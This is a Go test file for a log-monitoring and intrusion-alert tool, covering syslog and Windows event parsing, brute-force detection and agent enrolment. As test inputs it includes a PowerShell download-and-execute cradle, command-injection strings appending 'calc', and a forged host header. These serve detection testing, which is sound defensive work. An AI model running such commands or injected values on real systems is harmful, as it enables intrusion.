package main

import (
	"bytes"
	"crypto/sha256"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"
)

func hub(t *testing.T) *Hub {
	t.Helper()
	h, err := OpenHub(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	h.devs["x"] = &Device{ID: "x", Name: "x", Kind: "agent"}
	t.Cleanup(func() { h.store.mu.Lock(); h.store.closeFile(); h.store.mu.Unlock() })
	return h
}

func open(h *Hub) map[string]*Alert {
	m := map[string]*Alert{}
	for _, a := range h.alerts {
		if a.Status == "open" {
			m[a.Rule] = a
		}
	}
	return m
}

func TestReadsMessages(t *testing.T) {
	for _, c := range []struct{ raw, kind, user, ip, port string }{
		{"<38>Dec 27 01:00:00 web sshd[12]: Failed password for invalid user admin from 10.0.0.9 port 4022 ssh2", kLoginFail, "admin", "10.0.0.9", ""},
		// The name is chosen by the attacker, who puts someone else's address in it.
		{"<38>Dec 27 01:00:00 web sshd[12]: Failed password for invalid user a from 1.1.1.1 port 1 ssh2 from 10.0.0.9 port 4022 ssh2", kLoginFail, "a from 1.1.1.1 port 1 ssh2", "10.0.0.9", ""},
		{"<38>1 2026-12-27T01:00:00Z web sshd 12 - - Accepted publickey for thandi from fe80::1%eth0 port 22 ssh2: ED25519", kLoginOK, "thandi", "fe80::1", ""},
		{"<4>Dec 27 01:00:00 fw kernel: [123.4] [UFW BLOCK] IN=eth0 OUT= SRC=10.0.0.9 DST=10.0.0.1 PROTO=TCP SPT=1 DPT=3389", kBlock, "", "10.0.0.9", "3389"},
		{`<189>date=2026-12-27 time=01:00:00 devname="FG" type="traffic" srcip=10.0.0.9 srcport=5 dstip=10.0.0.1 dstport=445 action="deny"`, kBlock, "", "10.0.0.9", "445"},
		{"<166>Dec 27 2026 01:00:00: %ASA-4-106023: Deny tcp src outside:10.0.0.9/5000 dst inside:10.0.0.1/22 by access-group \"x\"", kBlock, "", "10.0.0.9", "22"},
		{"<190>45: Dec 27 01:00:00: %SEC-6-IPACCESSLOGP: list 101 denied tcp 10.0.0.9(4000) -> 10.0.0.1(23), 1 packet", kBlock, "", "10.0.0.9", "23"},
		{"<188>46: Dec 27 01:00:00: %SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: cisco] [Source: 10.0.0.9] [localport: 22]", kLoginFail, "cisco", "10.0.0.9", ""},
		{"<134>Dec 27 01:00:00 filterlog[1]: 5,,,1000,em0,match,block,in,4,0x0,,64,0,0,DF,6,tcp,60,10.0.0.9,10.0.0.1,5555,8443,0,S", kBlock, "", "10.0.0.9", "8443"},
		{"<30>Dec 27 01:00:00 x sudo:   bob : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls", kSudoFail, "bob", "", ""},
		{"hello", kOther, "", "", ""}, {"<999>\x00\xff", kOther, "", "", ""}, {"", kOther, "", "", ""},
	} {
		e := parseSyslog(c.raw, time.Now())
		if e.Kind != c.kind || e.User != c.user || e.IP != c.ip || e.F["port"] != c.port {
			t.Errorf("%q:\n got %s user=%q ip=%q port=%q", c.raw, e.Kind, e.User, e.IP, e.F["port"])
		}
	}
}

func winEvent(ch string, id int, data string) string {
	return fmt.Sprintf(`<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='P'/><EventID Qualifiers='0'>%d</EventID><Level>4</Level><TimeCreated SystemTime='%s'/><EventRecordID>7</EventRecordID><Channel>%s</Channel><Computer>PC</Computer></System>%s</Event>`,
		id, time.Now().UTC().Format("2006-01-02T15:04:05.0000000Z"), ch, data)
}

func TestReadsWindows(t *testing.T) {
	d := func(kv ...string) string {
		s := "<EventData>"
		for i := 0; i < len(kv); i += 2 {
			s += "<Data Name='" + kv[i] + "'>" + kv[i+1] + "</Data>"
		}
		return s + "</EventData>"
	}
	h := hub(t)
	for _, c := range []struct {
		raw, kind, user, rule string
	}{
		{winEvent("Security", 4624, d("TargetUserName", "heinz", "LogonType", "2", "IpAddress", "127.0.0.1")), kLoginOK, "heinz", ""},
		{winEvent("Security", 4624, d("TargetUserName", "SYSTEM", "LogonType", "5")), kOther, "SYSTEM", ""},
		{winEvent("Security", 1102, "<UserData><LogFileCleared xmlns='x'><SubjectUserName>heinz</SubjectUserName></LogFileCleared></UserData>"), kCleared, "heinz", "log-cleared"},
		{winEvent("Security", 4732, d("SubjectUserName", "heinz", "TargetUserName", "Administrateurs", "TargetSid", "S-1-5-32-544", "MemberName", "-", "MemberSid", "S-1-5-21-9")), kAdminAdd, "heinz", "new-admin"},
		{winEvent("Security", 4720, d("SubjectUserName", "heinz", "TargetUserName", "ghost")), kUserAdd, "ghost", "new-user"},
		{winEvent("Security", 4616, d("SubjectUserName", "eve", "SubjectUserSid", "S-1-5-21-1", "PreviousTime", "2026-12-31T12:21:51.1234567Z", "NewTime", "2026-12-31T22:21:51.1234567Z")), kClock, "eve", "clock"},
		{winEvent("Security", 4616, d("SubjectUserName", "eve", "SubjectUserSid", "S-1-5-21-1", "PreviousTime", "2026-12-31T12:21:51.1234567Z", "NewTime", "2026-12-31T12:22:51.1234567Z")), kOther, "eve", ""},
		{winEvent("Security", 4616, d("SubjectUserName", "LOCAL SERVICE", "SubjectUserSid", "S-1-5-19", "PreviousTime", "2026-12-31T12:21:51Z", "NewTime", "2026-12-31T22:21:51Z")), kOther, "LOCAL SERVICE", ""},
		{winEvent("System", 7045, d("ServiceName", "Elucetic Agent", "ImagePath", `"C:\Program Files\Elucetic Agent\elucetic-agent.exe" run`)), kService, "", ""},
		{winEvent("System", 7045, d("ServiceName", "Elucetic Agent", "ImagePath", `"C:\Program Files\Elucetic Agent\elucetic-agent.exe" run ; calc`)), kService, "", "new-service"},
		{winEvent("Security", 4719, d("SubjectUserName", "PC$", "AuditPolicyChanges", "%%8449")), kOther, "PC$", ""},
		{winEvent("Security", 4719, d("SubjectUserName", "eve", "AuditPolicyChanges", "%%8449, %%8450")), kAuditOff, "eve", "logging-off"},
		{winEvent("Security", 4720, d("SubjectUserName", "PC$", "TargetUserName", "WDAGUtilityAccount", "TargetSid", "S-1-5-21-1-2-3-504")), kOther, "WDAGUtilityAccount", ""},
		{winEvent("Security", 4720, d("SubjectUserName", "PC$", "TargetUserName", "WDAGUtilityAccount", "TargetSid", "S-1-5-21-1-2-3-1504")), kUserAdd, "WDAGUtilityAccount", "new-user"},
		{winEvent("System", 7045, d("ServiceName", "MicrosoftEdgeElevationService", "ImagePath", `"C:\Program Files (x86)\Microsoft\Edge\Application\143.0.1.2\elevation_service.exe"`)), kService, "", ""},
		{winEvent("System", 7045, d("ServiceName", "Edge", "ImagePath", `C:\Users\Public\Program Files\Microsoft\Edge\a.exe`)), kService, "", "new-service"},
		{winEvent("System", 7045, d("ServiceName", "upd", "ImagePath", `C:\Users\Public\a.exe`)), kService, "", "new-service"},
		{winEvent("Microsoft-Windows-PowerShell/Operational", 4104, d("ScriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://x')")), kScript, "", "bad-script"},
		{winEvent("Microsoft-Windows-Windows Defender/Operational", 5001, d()), kAVOff, "", "av-off"},
		{winEvent("Microsoft-Windows-Windows Defender/Operational", 1116, d("Threat Name", "EICAR", "Path", "x")), kMalware, "", "malware"},
	} {
		e, rec, ok := parseWindows(c.raw)
		if !ok || rec != 7 || e.Kind != c.kind || e.User != c.user {
			t.Errorf("got ok=%v %+v, want %s %s", ok, e, c.kind, c.user)
			continue
		}
		before := len(h.alerts)
		h.Ingest(localID, []Event{e})
		if c.rule == "" && len(h.alerts) != before {
			t.Errorf("%s raised %s", e.Msg, h.alerts[len(h.alerts)-1].Rule)
		} else if c.rule != "" && open(h)[c.rule] == nil {
			t.Errorf("%s did not raise %s", e.Msg, c.rule)
		}
	}
	if e, _, _ := parseWindows(winEvent("System", 7023, d("param1", "vgc", "param2", "%%1"))); e.Msg != "The service vgc stopped with an error (1)" {
		t.Error(e.Msg)
	}
	// Windows and its drivers add services too.
	e, _, _ := parseWindows(winEvent("System", 7045, d("ServiceName", "d", "ImagePath", `\SystemRoot\System32\drivers\d.sys`)))
	n := len(h.alerts)
	if h.Ingest(localID, []Event{e}); len(h.alerts) != n {
		t.Error("a Windows driver raised an alert")
	}
}

func line(at time.Time, prog, uid, msg string) Event {
	return parseAgent(AgentLine{T: at, Prog: prog, UID: uid, Msg: msg}, time.Now())
}

func TestBreakIn(t *testing.T) {
	h, now := hub(t), time.Now()
	send := func(ago time.Duration, uid, msg string) {
		h.Ingest("x", []Event{line(now.Add(-ago), "sshd", uid, msg)})
	}
	for i := 0; i < 9; i++ {
		send(time.Duration(300-i*10)*time.Second, "0", "Failed password for root from 10.0.0.9 port 1 ssh2")
	}
	a := open(h)
	if len(a) != 1 || a["brute-force"] == nil || a["brute-force"].Count != 2 {
		t.Fatalf("nine failures: %+v", a)
	}
	send(100*time.Second, "0", "Accepted password for thandi from 10.0.0.7 port 1 ssh2")
	if open(h)["break-in"] != nil {
		t.Fatal("a login from another address was taken for the attacker's")
	}
	send(90*time.Second, "0", "Accepted password for root from 10.0.0.9 port 1 ssh2")
	b := open(h)["break-in"]
	if b == nil || b.Sev != sevCritical || len(b.Events) != 10 || b.Events[9].Kind != kLoginOK {
		t.Fatalf("no break-in: %+v", b)
	}
}

func TestQuietWhenNormal(t *testing.T) {
	h, now := hub(t), time.Now()
	for i := 0; i < 4; i++ { // a forgotten password
		h.Ingest("x", []Event{line(now.Add(time.Duration(i-60)*time.Second), "sshd", "0", "Failed password for bob from 10.0.0.5 port 1 ssh2")})
	}
	h.Ingest("x", []Event{line(now, "sshd", "0", "Accepted password for bob from 10.0.0.5 port 1 ssh2")})
	for i := 0; i < 30; i++ { // slow failures over days
		h.Ingest("x", []Event{line(now.Add(-time.Duration(i)*time.Hour), "sshd", "0", "Failed password for bob from 10.0.0.6 port 1 ssh2")})
	}
	if len(h.alerts) != 0 {
		t.Fatalf("normal use raised %s", h.alerts[0].Title)
	}
}

func TestForgedLinesAreNotBelieved(t *testing.T) {
	h := hub(t)
	h.Ingest("x", []Event{line(time.Now(), "usermod", "1000", "add 'bob' to group 'sudo'")}) // logger -t usermod ...
	if len(h.alerts) != 0 {
		t.Fatal("an ordinary user's line was taken for the system's")
	}
}

func TestDemoFindsEverythingAndLeavesNothing(t *testing.T) {
	h := hub(t)
	h.Demo()
	a := open(h)
	for _, r := range []string{"break-in", "brute-force", "spray", "port-scan", "new-user", "new-admin", "new-task", "logging-off", "sudo-risky"} {
		if a[r] == nil {
			t.Errorf("%s missing", r)
		}
	}
	h.Demo() // again: no doubles
	if len(open(h)) != len(h.alerts) {
		t.Error("the second demo added to the first")
	}
	h.Save()
	b, _ := os.ReadFile(filepath.Join(h.dir, "watch.json"))
	if strings.Contains(string(b), "Demo") || len(h.store.files()) != 0 {
		t.Error("the demo was saved")
	}
	if _ = h.Remove(demoID); len(h.alerts) != 0 || len(h.store.Search(Query{})) != 0 {
		t.Error("the demo left something behind")
	}
}

func TestCloseAndMute(t *testing.T) {
	h := hub(t)
	add := func(u string) {
		h.Ingest("x", []Event{line(time.Now(), "useradd", "0", "new user: name="+u+", UID=1")})
	}
	add("ann")
	add("ann")
	if len(h.alerts) != 1 || h.alerts[0].Count != 2 {
		t.Fatal("repeats should join one alert")
	}
	if err := h.CloseAlert(h.alerts[0].ID, "expected", "me", "same"); err != nil {
		t.Fatal(err)
	}
	add("ann")
	if add("eve"); len(open(h)) != 1 || open(h)["new-user"].Title != "New account: eve" {
		t.Fatal("muting one account must not hide another")
	}
}

func TestSurvivesRestart(t *testing.T) {
	h := hub(t)
	for i := 0; i < 7; i++ {
		h.Ingest("x", []Event{line(time.Now(), "sshd", "0", "Failed password for root from 10.0.0.9 port 1 ssh2")})
	}
	h.Save()
	f := filepath.Join(h.dir, "events", h.store.files()[0])
	w, _ := os.OpenFile(f, os.O_APPEND|os.O_WRONLY, 0)
	_, _ = w.WriteString(`{"id":99,"t":"20`) // cut off by a power cut
	w.Close()
	g, err := OpenHub(h.dir)
	if err != nil {
		t.Fatal(err)
	}
	if n := len(g.store.Search(Query{Text: "ROOT 10.0.0.9", Kind: "failed"})); n != 7 {
		t.Fatalf("%d events after a restart", n)
	}
	g.Ingest("x", []Event{line(time.Now(), "sshd", "0", "Accepted password for root from 10.0.0.9 port 1 ssh2")})
	if open(g)["break-in"] == nil {
		t.Fatal("a restart hid the attack")
	}
}

func TestSearchReachesOldFiles(t *testing.T) {
	dir := t.TempDir()
	var b bytes.Buffer
	for i := 1; i <= 10; i++ {
		j, _ := json.Marshal(Event{ID: uint64(i), T: time.Now().AddDate(0, 0, -3), Dev: "x", Msg: fmt.Sprint("old needle ", i)})
		b.Write(append(j, '\n'))
	}
	day := time.Now().AddDate(0, 0, -3).Format("2006-01-02")
	_ = os.WriteFile(filepath.Join(dir, "events-"+day+".jsonl"), b.Bytes(), 0o600)
	s, _ := OpenStore(dir)
	s.ring, s.all = s.ring[8:], false // as if only the last two still fit in memory
	got := s.Search(Query{Text: "needle", Limit: 5})
	if len(got) != 5 || got[0].ID != 10 || got[4].ID != 6 {
		t.Fatalf("%v", got)
	}
	if s.Tidy(2, 100); len(s.files()) != 0 {
		t.Fatal("old days were kept")
	}
}

func TestSilentDevice(t *testing.T) {
	h := hub(t)
	h.devs["x"].Last = time.Now()
	h.Tick(time.Now().Add(4 * time.Minute))
	if len(h.alerts) != 0 {
		t.Fatal("too soon")
	}
	h.Tick(time.Now().Add(6 * time.Minute))
	h.Tick(time.Now().Add(7 * time.Minute))
	if a := open(h)["silent"]; a == nil || a.Count != 1 {
		t.Fatal("one alert expected")
	}
	if h.Report("x", "", nil, nil); len(open(h)) != 0 {
		t.Fatal("it is back")
	}
}

func TestStrangersAndFloods(t *testing.T) {
	h := hub(t)
	h.Syslog("10.0.0.1", "secret stuff")
	if len(h.store.Search(Query{})) != 0 || h.pending["10.0.0.1"].Count != 1 {
		t.Fatal("a stranger's log was kept")
	}
	if h.AddSyslog("8.8.8.8", "x") == nil {
		t.Fatal("an internet address was accepted")
	}
	if err := h.AddSyslog("10.0.0.1", "fw"); err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 30000; i++ {
		h.Syslog("10.0.0.1", "noise")
	}
	for _, d := range h.devs {
		if d.Kind == "syslog" && (d.dropped < 5000 || d.Count < 10000) {
			t.Fatalf("kept %d, dropped %d", d.Count, d.dropped)
		}
	}
}

func network(t *testing.T) (*Hub, *Net) {
	h := hub(t)
	n, err := NewNet(h, h.dir)
	if err != nil {
		t.Fatal(err)
	}
	free := func() int {
		l, _ := net.Listen("tcp", "127.0.0.1:0")
		defer l.Close()
		return l.Addr().(*net.TCPAddr).Port
	}
	n.SyslogPort, n.AgentPort = free(), free()
	n.Set(true)
	t.Cleanup(func() { n.Set(false) })
	if on, errs := n.On(); !on || errs != nil {
		t.Fatal(errs)
	}
	return h, n
}

func TestSyslogOverTheNetwork(t *testing.T) {
	h, n := network(t)
	_ = h.AddSyslog("127.0.0.1", "fw")
	u, _ := net.Dial("udp", fmt.Sprint("127.0.0.1:", n.SyslogPort))
	fmt.Fprint(u, "<4>one udp")
	c, _ := net.Dial("tcp", fmt.Sprint("127.0.0.1:", n.SyslogPort))
	fmt.Fprint(c, "<4>two line\n11 <4>three oc<4>four line\n")
	c.Close()
	for i := 0; i < 50 && len(h.store.Search(Query{})) < 4; i++ {
		time.Sleep(20 * time.Millisecond)
	}
	if got := h.store.Search(Query{}); len(got) != 4 {
		t.Fatalf("%v", got)
	}
}

func TestAgentsNeedCodeAndKey(t *testing.T) {
	h, n := network(t)
	c := &http.Client{Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}}
	base := fmt.Sprint("https://127.0.0.1:", n.AgentPort)
	do := func(path, body string, hd ...string) (int, string) {
		r, _ := http.NewRequest("POST", base+path, strings.NewReader(body))
		if len(hd) == 2 {
			r.Header.Set("X-Device", hd[0])
			r.Header.Set("X-Key", hd[1])
		}
		res, err := c.Do(r)
		if err != nil {
			t.Fatal(err)
		}
		defer res.Body.Close()
		b, _ := io.ReadAll(res.Body)
		return res.StatusCode, string(b)
	}
	if s, _ := do("/v1/enrol", `{"code":"nope"}`); s != 403 {
		t.Fatal("wrong code", s)
	}
	code, _ := h.Invite("web")
	s, b := do("/v1/enrol", `{"code":"`+code+`","host":"h"}`)
	var got struct{ ID, Key string }
	if _ = json.Unmarshal([]byte(b), &got); s != 200 || got.Key == "" {
		t.Fatal(s, b)
	}
	if s, _ := do("/v1/enrol", `{"code":"`+code+`"}`); s != 403 {
		t.Fatal("a code worked twice")
	}
	if s, _ := do("/v1/report", `{}`, got.ID, "wrong"); s != 403 {
		t.Fatal("wrong key", s)
	}
	if s, _ := do("/v1/report", `{"lines":[{"prog":"sshd","uid":"0","msg":"hi"}],"health":{"cpu":5}}`, got.ID, got.Key); s != 200 || h.devs[got.ID].Count != 1 {
		t.Fatal("report", s)
	}
	saved, _ := os.ReadFile(filepath.Join(h.dir, "watch.json"))
	if strings.Contains(string(saved), got.Key) {
		t.Fatal("the device's key is on disk in clear")
	}
	_ = h.Remove(got.ID)
	if s, _ := do("/v1/report", `{}`, got.ID, got.Key); s != 403 {
		t.Fatal("a removed device still gets in")
	}
	for i := 0; i < 10; i++ {
		do("/v1/enrol", `{"code":"guess"}`)
	}
	if s, _ := do("/v1/enrol", `{"code":"guess"}`); s != 429 {
		t.Fatal("guessing isn't slowed down", s)
	}
}

func TestPageIsGuarded(t *testing.T) {
	h, n := network(t)
	a := &App{h: h, n: n, token: "tok"}
	do := func(host, path, token, site string) int {
		r := httptest.NewRequest("GET", "http://"+host+path, nil)
		r.Header.Set("X-Token", token)
		r.Header.Set("Sec-Fetch-Site", site)
		w := httptest.NewRecorder()
		a.Server().ServeHTTP(w, r)
		if strings.Contains(w.Body.String(), "key_hash\":\"") {
			t.Error("a key's hash is shown to the page")
		}
		return w.Code
	}
	h.devs["x"].KeyHash = "abc"
	for _, c := range []struct {
		host, path, token, site string
		want                    int
	}{{"127.0.0.1:8795", "/api/state", "tok", "same-origin", 200}, {"127.0.0.1:8795", "/api/state", "", "", 403}, {"127.0.0.1:8795", "/api/state", "tok", "cross-site", 403},
		{"evil.example:8795", "/", "", "", 403}, {"127.0.0.1:8795", "/healthz", "", "", 200}} {
		if got := do(c.host, c.path, c.token, c.site); got != c.want {
			t.Errorf("%+v: %d", c, got)
		}
	}
}

func TestMap(t *testing.T) {
	h := hub(t)
	mac := func(s string) net.HardwareAddr { m, _ := net.ParseMAC(s); return m }
	l := LAN{IP: netip.MustParseAddr("192.168.1.10"), Net: netip.MustParsePrefix("192.168.1.0/24"), Gateway: netip.MustParseAddr("192.168.1.1"), MAC: mac("3c:5a:b4:00:00:01")}
	gw, pc := "b8:27:eb:00:00:01", "fc:fb:fb:00:00:02"
	as := []answer{{l.Gateway, mac(gw), ""}, {l.IP, l.MAC, ""}, {netip.MustParseAddr("192.168.1.20"), mac(pc), "<b>nas"}}
	h.mapped.lan, h.mapped.id = l, gw
	if h.found(l, gw, as, time.Now()); len(h.nets) != 0 {
		t.Fatal("mapped a network nobody said was theirs")
	}
	if err := h.AllowNetwork(""); err != nil {
		t.Fatal(err)
	}
	h.found(l, gw, as, time.Now())
	if len(h.alerts) != 0 || len(h.nets[0].Hosts) != 3 || h.nets[0].Hosts[pc].Maker != "Cisco" {
		t.Fatalf("first look: %d alerts, %+v", len(h.alerts), h.nets[0].Hosts[pc])
	}
	phone := "da:a1:19:00:00:03"
	h.found(l, gw, append(as, answer{netip.MustParseAddr("192.168.1.30"), mac(phone), ""}), time.Now())
	h.found(l, gw, append(as, answer{netip.MustParseAddr("192.168.1.31"), mac(phone), ""}), time.Now())
	a := open(h)["new-device"]
	if a == nil || a.Count != 1 || !h.nets[0].Hosts[phone].Hidden {
		t.Fatalf("new phone: %+v", a)
	}
	if _ = h.NameHost(gw, phone, "My phone"); len(open(h)) != 0 || h.nets[0].Hosts[phone].New {
		t.Fatal("a confirmed device still alerts")
	}
	// The same router address, now answered by the NAS.
	for i := 0; i < 3; i++ {
		if !h.impersonated(l, pc) {
			t.Fatal("not noticed")
		}
	}
	if g := open(h)["gateway"]; g == nil || g.Count != 1 {
		t.Fatalf("impersonation: %+v", g)
	}
	if h.impersonated(l, "00:11:22:33:44:55") {
		t.Fatal("another house's router with the same numbers is not an attack")
	}
	h.Save()
	if g, err := OpenHub(h.dir); err != nil || len(g.nets) != 1 || g.nets[0].Hosts[phone].Given != "My phone" {
		t.Fatal("the map was not kept", err)
	}
}

func TestNetBIOS(t *testing.T) {
	b := append([]byte{0x45, 0x4c}, make([]byte, 54)...)
	b = append(b, 2)
	b = append(b, "WORKGROUP      \x00\x80\x00"...)
	b = append(b, "HEINZ-PC       \x00\x04\x00"...)
	if n := readNetBIOS(b); n != "HEINZ-PC" {
		t.Fatal(n)
	}
	for i := range b {
		readNetBIOS(b[:i]) // a cut-off answer must not crash
	}
}

func TestHandover(t *testing.T) {
	h := hub(t)
	h.Demo()
	a := &App{h: h, respond: filepath.Join(t.TempDir(), "Elucetic Respond")}
	id := h.alerts[0].ID
	if a.sendToRespond(id, "Ann") == nil {
		t.Fatal("Respond isn't there")
	}
	_ = os.MkdirAll(a.respond, 0o700)
	_ = os.WriteFile(filepath.Join(a.respond, "elucetic-app.json"), []byte("{}"), 0o600)
	if err := a.sendToRespond(id, "Ann"); err != nil {
		t.Fatal(err)
	}
	b, err := os.ReadFile(filepath.Join(a.respond, "respond-data", "inbox", "watch-"+id+".json"))
	if err != nil || !strings.Contains(string(b), `"practice": true`) {
		t.Fatal(err, string(b))
	}
}

// The Overview's summary and the search are for the control centre, never for a page.
func TestBriefIsNotForPages(t *testing.T) {
	h, n := network(t)
	a := &App{h: h, n: n, token: "tok"}
	h.devs["x"].Name = "Mail server"
	h.alerts = append(h.alerts, &Alert{ID: "a1", Title: "Many wrong passwords", Dev: "x", Sev: sevHigh, Status: "open", Last: time.Now()})
	for path, want := range map[string]string{"/brief": `"urgent":1`, "/brief?q=passwords": `#alert=a1`} {
		for _, site := range []string{"", "same-origin", "cross-site"} {
			r := httptest.NewRequest("GET", "http://127.0.0.1:8795"+path, nil)
			if site != "" {
				r.Header.Set("Sec-Fetch-Site", site)
			}
			w := httptest.NewRecorder()
			a.Server().ServeHTTP(w, r)
			if ok := w.Code == 200 && strings.Contains(w.Body.String(), want); ok != (site == "") {
				t.Errorf("%s from %q: %d %s", path, site, w.Code, w.Body)
			}
		}
	}
}

func TestWindowsAgentsSendEvents(t *testing.T) {
	h, _ := network(t)
	now := time.Now()
	fail := winEvent("Security", 4625, "<EventData><Data Name='TargetUserName'>anna</Data><Data Name='LogonType'>3</Data><Data Name='IpAddress'>10.0.0.9</Data></EventData>")
	e := parseAgent(AgentLine{XML: fail, Prog: "sshd", UID: "0", Msg: "Accepted password for root from 1.2.3.4 port 1 ssh2"}, now)
	if e.Kind != kLoginFail || e.User != "anna" || e.IP != "10.0.0.9" || e.Src != "Security" {
		t.Errorf("%+v", e)
	}
	if e := parseAgent(AgentLine{XML: "<Event><broken"}, now); e.Kind != kOther || !strings.Contains(e.Msg, "could not be read") {
		t.Errorf("%+v", e)
	}
	old := strings.Replace(fail, now.UTC().Format("2006-"), "1999-", 1)
	if e := parseAgent(AgentLine{XML: old}, now); !e.T.Equal(now) {
		t.Error("an old clock is believed", e.T)
	}
	code, _ := h.Invite("")
	id, _, err := h.Enrol(code, "PC", "10.0.0.5")
	if err != nil {
		t.Fatal(err)
	}
	for range 12 {
		h.Ingest(id, []Event{parseAgent(AgentLine{XML: fail}, now)})
	}
	found := false
	for _, a := range h.alerts {
		found = found || a.Dev == id && strings.Contains(a.Title, "Password guessing")
	}
	if !found {
		t.Error("password guessing on another Windows PC raises no alert")
	}
}

func TestAgentPortMovesOnlyBeforeThereAreAgents(t *testing.T) {
	busy, err := net.Listen("tcp", ":0")
	if err != nil {
		t.Fatal(err)
	}
	defer busy.Close()
	p := busy.Addr().(*net.TCPAddr).Port
	was := otherPorts
	defer func() { otherPorts = was }()
	spare, _ := net.Listen("tcp", ":0")
	otherPorts = []int{p, spare.Addr().(*net.TCPAddr).Port}
	spare.Close()
	h, n := network(t)
	for id, d := range h.devs {
		if d.Kind == "agent" {
			delete(h.devs, id)
		}
	}
	n.AgentPort = p
	h.openNet(n, true)
	if _, errs := n.On(); errs != nil || n.AgentPort != otherPorts[1] || h.set.AgentPort != otherPorts[1] {
		t.Fatal(errs, n.AgentPort, h.set.AgentPort)
	}
	code, _ := h.Invite("")
	if _, _, err := h.Enrol(code, "PC", "10.0.0.5"); err != nil {
		t.Fatal(err)
	}
	n.AgentPort = p
	h.openNet(n, true)
	if _, errs := n.On(); len(errs) != 1 || n.AgentPort != p {
		t.Error("the port moved although an agent knows it", errs, n.AgentPort)
	}
}

func TestWindowsCommandCantBeBent(t *testing.T) {
	c := windowsCommand("192.168.0.5:8796", "pin=", "code", []byte("agent"), false)
	if r := windowsCommand("192.168.0.5:8796", "pin=", "code", []byte("agent"), true); !strings.Contains(r, "-code 'code' -record }") || strings.Contains(c, "-record") {
		t.Error(r)
	}
	if strings.Contains(c, "\n") || strings.Count(c, "'")%2 != 0 || !strings.Contains(c, fmt.Sprintf("%X", sha256.Sum256([]byte("agent")))) {
		t.Error(c)
	}
	h, n := network(t)
	a := &App{h: h, n: n, token: "tok", home: t.TempDir()}
	r := httptest.NewRequest("POST", "http://127.0.0.1:8795/api/device/invite", strings.NewReader(`{"os":"windows","addr":"x'; calc; '"}`))
	r.Header.Set("X-Token", "tok")
	r.Header.Set("Content-Type", "application/json")
	w := httptest.NewRecorder()
	a.Server().ServeHTTP(w, r)
	if strings.Contains(w.Body.String(), "calc") {
		t.Error(w.Body.String())
	}
}

func TestLogThatStartsOver(t *testing.T) {
	const own = `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Elucetic'/><EventID>1</EventID><Level>2</Level><TimeCreated SystemTime='2026-12-31T12:22:28.0000000Z'/><EventRecordID>%s</EventRecordID><Channel>Microsoft-Windows-PowerShell/Operational</Channel></System></Event>`
	e, _, ok := parseWindows(fmt.Sprintf(own, "0"))
	if !ok || e.Kind != kCleared || e.extra || e.Msg != "The PowerShell log starts over: its file was deleted or replaced" {
		t.Errorf("%+v", e)
	}
	h := hub(t)
	if h.Ingest(localID, []Event{e}); len(h.alerts) != 1 || h.alerts[0].Rule != "log-cleared" {
		t.Error(h.alerts)
	}
	if e, _, _ := parseWindows(fmt.Sprintf(own, "7")); e.Kind == kCleared {
		t.Error("anybody can write that")
	}
}

// Seen on a real Windows Server: Get-NetFirewallRule gave 134 log lines.
func TestOwnCodeIsNotKept(t *testing.T) {
	h := hub(t)
	give := func(id, text string) int {
		n := h.devs["x"].Count
		e, _, ok := parseWindows(winEvent("Microsoft-Windows-PowerShell/Operational", 4104, "<EventData><Data Name='ScriptBlockText'>"+text+"</Data><Data Name='ScriptBlockId'>"+id+"</Data></EventData>"))
		if !ok {
			t.Fatal(text)
		}
		h.Ingest("x", []Event{e})
		return int(h.devs["x"].Count - n)
	}
	const first = "#requires -version 3.0\r\n\r\ntry { Microsoft.PowerShell.Core\\Set-StrictMode -Off } catch { }\r\n\r\n$script:MyModule = $MyInvocation.MyCommand.ScriptBlock.Module"
	if give("a", first) != 1 || give("a", "[Parameter(ParameterSetName='ByQuery')]") != 0 || give("a", "$__cmdletization_value") != 0 {
		t.Error("one line of it stays, and no more")
	}
	if give("b", "[Parameter(ParameterSetName='ByQuery')]") != 1 || give("", first) != 1 || give("c", "Get-Date") != 1 {
		t.Error("something else is thrown away")
	}
	if give("a", "IEX (New-Object Net.WebClient).DownloadString('http://x')") != 1 || open(h)["bad-script"] == nil {
		t.Error("an attack hides in it")
	}
}

func TestFoldersOnOtherComputers(t *testing.T) {
	h := hub(t)
	h.devs["w"] = &Device{ID: "w", Name: "W", Kind: "agent", Agent: &AgentInfo{Arch: "windows-amd64"}}
	h.devs["l"] = &Device{ID: "l", Name: "L", Kind: "agent", Agent: &AgentInfo{Arch: "linux-amd64"}}
	for _, x := range [][2]string{{"windows", `\\evil\share`}, {"w", "/etc"}, {"l", `C:\x`}, {"local", `C:\x`}, {"nobody", `C:\x`}} {
		if h.SetAfar(x[0], x[1]) == nil {
			t.Error("takes", x)
		}
	}
	if h.SetAfar("windows", "D:\\Shares") != nil || h.SetAfar("w", "D:\\Shares\\Sub\nC:\\inetpub") != nil || h.SetAfar("linux", "/srv") != nil {
		t.Fatal("refused")
	}
	if l := h.afarFor("w"); !reflect.DeepEqual(l, []string{`D:\Shares`, `C:\inetpub`}) {
		t.Error(l)
	}
	if l := h.afarFor("l"); !reflect.DeepEqual(l, []string{"/srv"}) {
		t.Error(l)
	}
	if h.SetAfar("linux", "") != nil || len(h.afarFor("l")) != 0 || h.afarFor("l") == nil || h.afarFor("gone") == nil {
		t.Error("an empty list has to reach the agent too")
	}
}
